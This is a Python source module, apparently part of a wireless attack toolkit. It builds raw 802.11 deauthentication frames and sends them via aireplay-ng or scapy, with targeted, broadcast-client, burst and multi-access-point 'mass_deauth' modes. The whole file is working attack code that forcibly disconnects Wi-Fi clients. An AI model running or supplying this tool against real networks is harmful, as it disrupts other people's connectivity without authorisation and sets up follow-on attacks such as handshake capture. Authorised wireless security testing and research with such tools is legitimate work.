"""
Deauthentication attack module.
Packet construction separated from send/receive logic.
Targeted and broadcast deauth, burst mode, reason codes.
"""
import struct
import time
from typing import Optional

from core.adapter import create_io, PacketIO
from core.native import has_tool, aireplay_deauth


def build_deauth_frame(bssid: str, client: str = "FF:FF:FF:FF:FF:FF",
                       reason: int = 7) -> bytes:
    """Build a raw 802.11 deauthentication frame.
    reason 7 = Class 3 frame received from nonassociated STA.
    """
    # Radiotap header (minimal)
    radiotap = struct.pack("<BBHII",
        0x00, 0x00,   # version=0, pad=0
        0x000c,        # length=12 (8 + 4 bytes padding)
        0x00000000,    # present flags (no antenna/rate info)
        0x00000000     # extra padding to reach 12 bytes
    )

    # 802.11 management frame header
    # Frame Control: type=00 (mgmt), subtype=12 (deauth)
    fc = 0x00C0  # Management, Deauthentication

    bssid_bytes = _mac2bytes(bssid)
    client_bytes = _mac2bytes(client)

    # 802.11 header
    dot11_hdr = struct.pack("<H",
        fc
    ) + struct.pack("<H", 0x0000)  # duration
    dot11_hdr += client_bytes      # addr1 (destination)
    dot11_hdr += bssid_bytes       # addr2 (source)
    dot11_hdr += bssid_bytes       # addr3 (BSSID)
    dot11_hdr += struct.pack("<H", 0x0000)  # seq ctl

    # Deauth body: reason code
    deauth_body = struct.pack("<H", reason)

    return radiotap + dot11_hdr + deauth_body


class DeauthAttack:
    """Deauthentication attack engine."""

    def __init__(self, iface: str = "", backend: str = "auto"):
        self.iface = iface
        self.backend = backend
        self._io: Optional[PacketIO] = None
        self._running = False

    def attack(self, bssid: str, client: str = "FF:FF:FF:FF:FF:FF",
               count: int = 10, burst: int = 1, reason: int = 7) -> int:
        """Send deauth packets. Returns count sent.
        Must specify bssid — no broadcast wildcard allowed.
        """
        if bssid == "FF:FF:FF:FF:FF:FF" or not bssid:
            raise ValueError("Target BSSID must be explicitly specified")

        # Prefer aireplay-ng for reliability
        if has_tool("aireplay-ng") and self.backend != "scapy":
            result = aireplay_deauth(count, bssid, client, self.iface)
            return count if result.success else 0

        return self._deauth_scapy(bssid, client, count, burst, reason)

    def _deauth_scapy(self, bssid: str, client: str,
                      count: int, burst: int, reason: int) -> int:
        """Use scapy/raw socket for deauth."""
        self._io = create_io(backend="scapy", iface=self.iface)

        frame = build_deauth_frame(bssid, client, reason)
        sent = 0

        for _ in range(count):
            if burst > 1:
                for _ in range(burst):
                    if self._io.send(frame, self.iface):
                        sent += 1
                    time.sleep(0.01)
            else:
                if self._io.send(frame, self.iface):
                    sent += 1
            time.sleep(0.05)

        self._io.close()
        return sent

    def mass_deauth(self, targets: list[str], count: int = 5) -> dict:
        """Deauth multiple APs. Returns {bssid: sent_count}."""
        results = {}
        for bssid in targets:
            try:
                results[bssid] = self.attack(bssid=bssid, count=count)
            except ValueError:
                results[bssid] = 0
        return results

    def stop(self):
        self._running = False
        if self._io:
            self._io.close()


def _mac2bytes(mac: str) -> bytes:
    return bytes(int(b, 16) for b in mac.replace("-", ":").split(":")[:6])
